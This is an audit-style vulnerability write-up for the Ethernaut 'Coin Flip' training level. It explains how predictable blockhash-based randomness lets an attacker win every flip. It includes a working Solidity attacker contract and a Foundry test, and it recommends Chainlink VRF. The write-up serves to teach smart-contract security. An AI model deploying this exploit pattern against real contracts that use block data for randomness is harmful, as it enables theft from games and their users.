# [H-1] Weak randomness in `CoinFlip::flip` lets anyone know the outcome in advance and win every time

**Level:** Ethernaut 03, Coin Flip

## Description
`flip()` derives the result from `blockhash(block.number - 1)` divided by a constant, `FACTOR`. Both values are public, so an attacking contract can run the same calculation in the same transaction and pass the correct guess to `flip()`.

## Impacts
An attacker can win every flip and reach any win streak, completely breaking the game's fairness. It takes one transaction per block.

## Proof of Concept
```solidity
contract CoinFlipAttack {
    ICoinFlip public target;
    uint256 public consecutiveWins;
    uint256 lastHash;
    uint256 FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;

    constructor(address _target){
        target  = ICoinFlip(_target);
    }

    function Attack() public {
         uint256 blockValue = uint256(blockhash(block.number - 1));
        bool guess = (blockValue / FACTOR) == 1;
        target.flip(guess);
    }
   
}

    function testAttackerCanWin() public {
        for (uint i = 0; i < 10; i++) {   
            vm.roll(block.number + 1); // Move to the next block 
            attack.Attack();
        }
        assertEq(coinFlip.consecutiveWins(), 10);
    }

```

## Recommended Mitigation
Do not use block data as randomness. Use a verifiable source such as Chainlink VRF, where the result arrives in a later transaction, after the guess is locked in.

## How I spotted it
The outcome depended only on a previous blockhash and a constant, both of which any contract can read.
